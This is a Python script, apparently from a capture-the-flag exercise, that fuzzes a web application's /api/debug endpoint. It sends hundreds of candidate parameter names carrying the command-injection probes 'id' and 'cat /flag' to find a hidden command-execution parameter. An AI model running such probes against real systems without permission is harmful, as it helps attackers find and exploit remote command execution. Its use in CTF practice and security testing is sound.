#!/usr/bin/env python3
"""GET /api/debug with all candidate param names at once (chunked) to find a hidden cmd param."""
import sys, json, time, urllib.parse
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def main():
    cands = json.load(open('/home/thinh/ctf/bypassctf/scratch/73/exchange_field_cands.json'))
    cands = list(dict.fromkeys(cands + ["cmd","command","exec","shell","q","query","input","code","run","c","x","id"]))
    st0, hd0, b0 = gw.http_get("/api/debug")
    print("baseline", st0, len(b0), b0[:120], flush=True)
    for val in ["id", "cat /flag"]:
        for i in range(0, len(cands), 250):
            chunk = cands[i:i+250]
            qs = "&".join(urllib.parse.quote(k) + "=" + urllib.parse.quote(val) for k in chunk)
            st, hd, b = gw.http_get("/api/debug?" + qs, timeout=20)
            if st != st0 or b != b0:
                print("DIFF chunk", i, "val", val, "=>", st, b[:300], flush=True)
            time.sleep(0.7)
        print("val done", val, flush=True)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
